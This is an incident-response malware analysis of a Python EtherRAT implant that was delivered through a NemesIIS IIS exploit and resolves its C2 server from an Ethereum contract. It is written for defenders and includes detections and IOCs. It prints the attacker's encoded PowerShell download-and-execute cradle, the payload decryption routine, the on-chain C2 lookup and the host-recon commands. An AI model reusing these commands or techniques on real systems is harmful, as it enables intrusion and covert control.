---
id: etherrat-python-nemesiis
title: "After NemesIIS, a Python EtherRAT Asks Ethereum for Its C2"
summary: "A NemesIIS exploit drops a PowerShell loader that brings its own Python and runs an EtherRAT build that reads its C2 from an Ethereum contract."
category: DFIR
date: 2026-12-11
tags: [rat, etherrat, delivery-chain, windows, malware]
---

# After NemesIIS, a Python EtherRAT Asks Ethereum for Its C2

*Sanitized: no client-identifying details. IOCs shared for defensive use.*

## TL;DR

- A NemesIIS (`CVE-2026-142748`) exploit command was blocked on a monitored IIS host, leaving the encoded PowerShell cradle (`1.ps1` from `45.86.68[.]64`) intact for recovery and lab detonation.
- `1.ps1` unpacks embeddable Python 3.11.7 in memory, decrypts a 21 KB pure-Python **EtherRAT** implant (rolling XOR + AES-256-CBC), and launches it from `%TEMP%\EdgeComponentStaging\`.
- The implant resolves its C2 from an Ethereum smart contract across 7 public RPCs, negotiates RSA-OAEP + AES-256-CBC + HMAC-SHA256 sessions disguised as static web assets, and runs returned Python tasks via `exec()`.
- Two live sandbox runs showed automated host-triage recon on first check-in followed by encrypted `// ping` heartbeats (operator-gated beyond triage); on-chain history confirmed a single-use burner wallet that deployed the contract and rotated the C2 to `proxy2.plexmex1bcd[.]tech` within 4 hours.

```
CLASS   : Post-exploitation loader -> RAT
VECTOR  : NemesIIS (CVE-2026-142748) ASP.NET RCE -> encoded PowerShell
IMPLANT : EtherRAT, Python variant (stdlib only, pure-Python AES and RSA)
C2      : Ethereum contract 0xe2204a08... -> proxy2.plexmex1bcd[.]tech (68.164.5[.]179)
IMPACT  : Dormant foothold; automated triage recon, then operator-tasked Python exec()
```

## Attack Chain

<!-- chain -->

```
NemesIIS RCE → cmd /c powershell -EncodedCommand
  → IEX hxxp://45.86.68[.]64/1.ps1
  → embeddable Python 3.11.7 zip from python.org, extracted from memory
  → 417 shuffled Base64 chunks → rolling XOR → AES-256-CBC → <16-hex>.py
  → pythonw.exe %TEMP%\EdgeComponentStaging\<16-hex>.py
  → CIS language check → Startup .cmd + MicrosoftEdgeUpdateTask<4-hex>
  → eth_call to 7 RPC nodes → proxy2.plexmex1bcd[.]tech
  → RSA key exchange → long-poll for Python tasks → exec()
  → first task: host recon via powershell / wmic / reg query
```

## Analysis

### 1. Exploit to loader

The command was caught and blocked at execution on a monitored IIS host, but it survived in full in the telemetry. It wraps an encoded PowerShell download cradle and writes output to two temp files with an end marker:

```
cmd /c (powershell.exe -NoProfile -ExecutionPolicy Bypass -EncodedCommand <b64>)
  > %TEMP%\o 2> %TEMP%\e & echo NEMESIIS-END>>%TEMP%\o

<b64> = [Net.ServicePointManager]::SecurityProtocol=Tls12;
        IEX(New-Object Net.WebClient).DownloadString('hxxp://45.86.68[.]64/1.ps1')
```

`1.ps1` poses as a "Microsoft .NET Runtime component loader" with fake KB and Edge version comments. Every type name and path sits in a 58-entry hex table decoded with byte arithmetic and a 23-byte XOR key. I reimplemented the decoder in Python to read it. Entry 56 is `python-3.11.7-embed-amd64.zip` on python.org. The loader downloads it straight into a `MemoryStream`, extracts it, and retries up to 3 times. Each failure is reported to `hxxp://45.86.68[.]64/debug?m=<message>`, which gives the operator a remote error log.

The loader still carries parts of an older build. Its string table decodes `Invoke-WebRequest`, `Expand-Archive`, `python.zip` and `_task.vbs`, and none of them are used. The `_task.vbs` name is even saved in the loader's config file, but no VBS is ever written. An install-path function is defined and never called. Two comments are in Russian, and one says "unpack from memory without creating python.zip". So the earlier build most likely wrote the zip to disk and launched through a VBS file (Medium). The Russian is a weak signal, since comments get copied.

The loader writes the child's PID to `EdgeComponentStaging\.pid` and won't start a second copy while that PID is alive. If the server gets exploited again, the implant still runs only once.

### 2. Decrypting the implant

The implant is stored as 417 Base64 chunks plus an index array that puts them back in order. A 48-byte blob holds the AES key (first 32 bytes) and IV (last 16). Before AES, there's a custom rolling XOR whose state is fed by the previous ciphertext byte, so a plain XOR tool won't undo it:

```
state = sum(key[0:32]) & 0xFF
for i, c in enumerate(buf):
    buf[i] = c ^ state
    state  = (state * 7 + c + (i & 0xFF)) & 0xFF
# then AES-256-CBC / PKCS7
```

Running that and then `openssl enc -d -aes-256-cbc` gave clean Python source. I did it twice, with two separate scripts, and got the same SHA-256 both times. The loader writes this source to disk as plaintext, so `%TEMP%\EdgeComponentStaging\<16-hex>.py` is recoverable on a live host.

### 3. The implant: EtherHiding, crypto, exec

**Geofence.** It checks the locale and `GetUserDefaultUILanguage` against Russian, Ukrainian, Belarusian, Kazakh, Kyrgyz, Tajik, Armenian and Azerbaijani. On a match it deletes its install folder and exits.

**Persistence.** It writes `MicrosoftEdgeUpdate.cmd` into the Startup folder and creates an ONLOGON task `MicrosoftEdgeUpdateTask<4-hex>`. It never copies itself, so both point back at the `.py` in `%TEMP%`. Clearing `EdgeComponentStaging` breaks persistence. There's no persistence on Linux or macOS. Its config folder isn't random: it comes from `md5(COMPUTERNAME + USERNAME + "py")`, so responders can work out the exact path for a given host and user.

**C2 lookup.** Nothing in the binary names the C2. It sends `eth_call` with selector `0x7d434425` and the owner wallet to a contract on Ethereum mainnet. It asks 7 public RPC providers and checks again every 300 s. It takes the most common answer, but it needs no quorum, so a single node that answers is enough. I ran the same call myself:

```
eth_call  to   0xe2204a0869ace9db931fb79730ae9fa867a67de8
          data 0x7d434425 + 0x9273d0f83E040300d0AF2CCd6e36d80626ee844e (padded)
result    "hxxps://proxy2.plexmex1bcd[.]tech"
```

The fallback is `http://localhost:3000`, which looks like the dev backend left in.

The contract's history is short and self-contained. The owner wallet deployed it, is the only address ever to write to it, and did everything in four transactions: funded once with 0.01 ETH, deploy, then two `setString` calls. It pointed the contract at the apex domain 72 seconds after funding and switched it to `proxy2` 3 h 48 min later, about an hour after `proxy2`'s certificate was issued. The contract is unverified and holds just the two methods the implant needs (`getString(address)`, `setString(string)`) — a reusable EtherHiding template, not the long-running Node EtherRAT contract. Running implants pick up a C2 change on their next 300 s refresh.

Following the money goes nowhere. The wallet that funded the owner is itself a pass-through: it pays a spread of unrelated wallets and is topped up in small, varied amounts, the shape of a swap or OTC hop rather than an operator treasury. No other EtherHiding contract, and no reused operator wallet, is reachable from it on-chain. The lasting pivots are off-chain: the hardcoded RSA public key, the `BUILD_ID`, the relay infrastructure, and the contract bytecode as a fingerprint for sibling deployments.

**Channel.** The implant generates 64 random bytes: an AES-256 key and an HMAC-SHA256 key. It wraps them with a hardcoded RSA-2048 key (OAEP-SHA1) and POSTs them as `.../<8-hex>.png?b=<BUILD_ID>`. Polls go to `/api/<8-hex>/<BOT_ID>/<8-hex>.{png|jpg|gif|css|ico|webp}` with the header `X-Bot-Type: python`. TLS verification is turned off. AES and RSA are written in pure Python, so it needs nothing beyond the stdlib. A code comment still says the key is wrapped with PKCS1 v1.5, but the code uses OAEP. The developer switched the padding when Node 22 started blocking it and didn't update the comment.

**Tasks.** Any decrypted reply is run with `exec()` in a daemon thread, alongside a shared dict that a comment says is for keylogger, clipboard and desktop modules. When the operator has nothing to run, the server answers each poll with an encrypted `// ping` — a heartbeat the implant ignores because of the `//` filter. So most of the time the implant just holds the foothold open and waits.

**It's EtherRAT.** The developer comments say so directly: `'py' salt keeps Python bots out of the Node install path`, `never reuse Node cfg key "0"`, and `Node >=22 blocks PKCS1v1.5 privateDecrypt`. This Python bot shares a backend with the Node.js EtherRAT. The contract selector, 7-RPC majority vote and 300 s refresh match the Node variant. The `//` no-op filter is a leftover from JavaScript.

**The relay.** A scan of `68.164.5[.]179` showed Debian 13 with nginx on 80/443, plus RDP, WinRM, MSSQL and something on 6666. The self-signed WinRM cert was issued about 1.5 hours before the scan. A NemesIIS exploitation source, `68.164.5[.]119`, sits in the same /24 as the relay. Certificate-transparency logs show only two names ever issued under the apex — `plexmex1bcd[.]tech` and `proxy2.plexmex1bcd[.]tech` — with the apex cert cut about an hour before the on-chain `setString` to it, so CT tells the same apex-to-`proxy2` rotation the blockchain does.

### 4. Live run: the first task

I ran the loader in a sandbox (English Windows 10, real internet). The whole chain played out as the code says: the Python download, the staging folder, the `.pid` file, both persistence files and the task `MicrosoftEdgeUpdateTaska2f3`. The dropped `.py` has the same hash as my decrypted copy, plus a UTF-8 BOM. Then it queried all 7 RPC hosts and connected to `proxy2`.

Most polls took about 30 s and returned about 5 KB, which is mostly the TLS handshake. Two replies right after the key exchange were about 26 KB each. A few seconds later, the implant started spawning recon commands, and the same set ran twice, about 2.4 s apart:

```
T = pythonw.exe start
T+0.4 s   cmd /c "ver"                       (Python's platform module)
T+2.2 s   Startup .cmd + schtasks /Create
T+5.0 s   powershell -NoProfile -NonInteractive -WindowStyle Hidden -Command
            [System.Globalization.CultureInfo]::InstalledUICulture.Name
          wmic OS get TotalVisibleMemorySize /value
          reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion" /v ProductName
          powershell … Get-CimInstance Win32_ComputerSystem → Domain|PartOfDomain
          reg query HKLM\SOFTWARE\Microsoft\Cryptography /v MachineGuid
          powershell … (Get-WmiObject Win32_VideoController).Name
          powershell … Get-CimInstance root/SecurityCenter2 AntivirusProduct
T+7.4 s   same set again (second task)
```

That's a triage profile: is the host domain-joined, is it a VM (GPU name, RAM), and what antivirus it runs. The tasks came about 5 s after check-in, too fast for a person, so this first profiling looks automated. In 9 minutes, the tasks wrote no files and left no screenshots, keylogs or clipboard dumps.

A second run told the other half of the story. I patched a copy of the implant to log every decrypted reply, verified it against the live key exchange, and let it beacon. Over a few hundred polls it received nothing but `// ping` — the encrypted heartbeat — and never a task. The server was plainly alive: nearly a thousand packets across 53 connections to `proxy2`, every `// ping` decrypting cleanly with the logged session key. So the two runs bracket the behaviour: new victims get an automated triage sweep, and anything beyond that is operator-gated. On a host that reads like a throwaway sandbox, no operator spent a hands-on session. The keylogger, clipboard and desktop capability named in the code is latent, invoked by hand when a victim is worth it — I saw the triage, not the operator. I also never recovered the triage module's own source: Python's OpenSSL traffic isn't in the sandbox TLS key log, and the first run wasn't instrumented to catch it.

## Timeline

T = the owner wallet is funded (on-chain timestamps).

```
T+0            0xf813…443B sends 0.01 ETH to the owner wallet
T+48 s         Owner deploys contract 0xe2204a08…
T+72 s         setString("hxxps://plexmex1bcd[.]tech")
T+2 h 49 min   Let's Encrypt cert for proxy2.plexmex1bcd[.]tech valid from
T+3 h 48 min   setString("hxxps://proxy2.plexmex1bcd[.]tech")
T+17 h 37 min  Self-signed WinRM cert on 68.164.5[.]179 valid from
T+19 h 13 min  My scan of 68.164.5[.]179
```

## Open Questions

- **Beyond triage:** I observed the automated triage recon and the `// ping` heartbeat, but never an operator-tasked module. Keylogging, clipboard and screen capture are named in the code and were not seen. Whether tasking past triage is manual or rule-based is unconfirmed.
- **Triage module source:** The recon behaviour is from the process tree; I didn't recover the module's code. The decrypted channel only yields what the operator sends, and this host was only ever sent pings.
- **Funder:** I don't know who controls `0xf813…`. It behaves like a swap/intermediary hop, and the trail ends there.
- **Sibling contracts:** The contract bytecode is a reusable template; I haven't swept mainnet for other deployments of it.
- **Authoring:** The code shows signs of iterative or assisted development — a comment that contradicts the code, verbose intent comments, dead leftover strings and an unused function. Russian comments point to a Russian-speaking developer. Low confidence; none of it fingerprints a specific tool, and comments carry over between builds.
- **Same operator for .119 and .179:** Medium. It rests on /24 proximity and timing, not shared artifacts.
- **Port 6666:** The relay exposes an unfingerprinted listener on 6666 (from a host scan). It may be an operator panel or an alternate channel; unconfirmed, and I didn't probe it.

## Detection

- **NemesIIS output marker:** `cmd.exe` command lines containing `echo NEMESIIS-END` or redirecting to `%TEMP%\o` / `%TEMP%\e`. The parent wasn't in what I had; on an ASP.NET RCE, expect `w3wp.exe`.
- **Python from `EdgeComponentStaging`:** `python.exe`/`pythonw.exe` running from `%TEMP%\EdgeComponentStaging\python-3.11.7-embed-amd64\`, or any `.py` or `.pid` written to that folder.
- **Edge-named persistence pointing at `%TEMP%`:** a task `MicrosoftEdgeUpdateTask????` or Startup `MicrosoftEdgeUpdate.cmd` whose action runs Python against a `%TEMP%` path.
- **Recon under `pythonw.exe`:** `pythonw.exe` as the parent of `powershell -NoProfile -NonInteractive -WindowStyle Hidden` querying `SecurityCenter2` / `Win32_VideoController`, or of `reg query …\Cryptography /v MachineGuid` and `wmic OS get TotalVisibleMemorySize`. Also `cmd /c "ver"` spawned by a `pythonw.exe` from a temp folder.
- **Ethereum RPC from a server:** a non-browser process on an IIS host POSTing to `ethereum-rpc.publicnode.com`, `eth.drpc.org`, `rpc.mevblocker.io`, `rpc.flashbots.net`, `eth.merkle.io`, `mainnet.gateway.tenderly.co` or `eth-mainnet.public.blastapi.io`.
- **Beacon shape:** HTTP header `X-Bot-Type: python`, or URIs like `/api/<8-hex>/<uuid4>/<8-hex>.png?b=aa3e9988-...` carrying the build ID.

## ATT&CK

| ID | Technique | Where |
|----|-----------|-------|
| T1190 | Exploit Public-Facing Application | NemesIIS RCE |
| T1059.001 | Command and Scripting Interpreter: PowerShell | Encoded cradle, `1.ps1` |
| T1105 | Ingress Tool Transfer | `1.ps1`, embeddable Python |
| T1027 | Obfuscated Files or Information | String table, chunked + XOR + AES payload |
| T1059.006 | Command and Scripting Interpreter: Python | Implant, `exec()` tasks |
| T1614.001 | System Location Discovery: System Language Discovery | CIS check |
| T1070.004 | Indicator Removal: File Deletion | Self-delete on CIS match |
| T1547.001 | Boot or Logon Autostart Execution: Registry Run Keys / Startup Folder | `MicrosoftEdgeUpdate.cmd` |
| T1053.005 | Scheduled Task/Job: Scheduled Task | `MicrosoftEdgeUpdateTask<4-hex>` |
| T1036.004 | Masquerading: Masquerade Task or Service | Edge update names |
| T1102.001 | Web Service: Dead Drop Resolver | Ethereum contract |
| T1071.001 | Application Layer Protocol: Web Protocols | Fake image/CSS polling |
| T1573.002 | Encrypted Channel: Asymmetric Cryptography | RSA-OAEP key exchange |
| T1082 | System Information Discovery | First task: OS, RAM, domain, GPU |
| T1012 | Query Registry | First task: ProductName, MachineGuid |
| T1047 | Windows Management Instrumentation | First task: `wmic`, `Get-CimInstance` |
| T1518.001 | Software Discovery: Security Software Discovery | First task: SecurityCenter2 AV query |

## IOCs

### Network

```
45.86.68[.]64                          Loader host (hxxp://45.86.68[.]64/1.ps1, /debug?m=)
proxy2.plexmex1bcd[.]tech              C2 relay (resolved on-chain)
plexmex1bcd[.]tech                     Apex
68.164.5[.]179                         C2 relay IP
68.164.5[.]119                         Same /24 as the relay, NemesIIS exploitation source
0xe2204a0869ace9db931fb79730ae9fa867a67de8   Ethereum C2 contract
0x9273d0f83E040300d0AF2CCd6e36d80626ee844e   Contract deployer / setter / owner key
0xf813a0b4e4FF06E50dDA05a269FCb97cE10A443B   Funded the owner wallet (controller unknown)
0xa7e329d1e07a8b739d6534e74e0d90c618988c25d9c7338ddf4643c9a4cc2e36   Contract creation tx
0xe30727f68c70bc7d2f771a04c2a05050c714efd8b911c5563ea194061994230a   setString(proxy2) tx
0x7d434425                             Selector getString(address); 0x7fcaf666 setString(string)
aa3e9988-5b7b-4f72-89ee-ae797b369ba1   BUILD_ID (in every C2 URL)
X-Bot-Type: python                     HTTP header
```

### Hashes

```
1.ps1 (loader)        f0f436e4958bdffbd1f9fcdea4ea4ca33cdcdf66d6127d7e26df7dc22f1164fa
stage 2 (.py)         cf2dc075d656abbecdd7bbb15f99e5e95466b69c00503e4237e9613c6341cef9
proxy2 TLS cert       3d3cf87e3fe77bef1fffc3343130590beb5ecded8bcada817e8e1df46475bbe3
RSA modulus prefix    94e2a4915b94a23d719b61aff0bd3fcb
```

### Host

```
%TEMP%\o, %TEMP%\e                                   Exploit output files
%TEMP%\EdgeComponentStaging\<16-hex>.py              Plaintext implant
%TEMP%\EdgeComponentStaging\python-3.11.7-embed-amd64\
%TEMP%\EdgeComponentStaging\.pid                     Running implant PID
%TEMP%\EdgeComponentStaging\<6-hex>                  Loader config (Base64 JSON: sessionId, scriptFile, taskFile)
%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup\MicrosoftEdgeUpdate.cmd
Scheduled task MicrosoftEdgeUpdateTask<4-hex> (ONLOGON)
%LOCALAPPDATA%\<Microsoft|Windows|Programs|Packages|Google>\<Services|Components|Assemblies|Extensions|Modules>\<4-hex>\<8-hex>_svc.cmd
%APPDATA%\.py_bot_id
%APPDATA%\svchost_py.log                             Only if remote debug is on
```
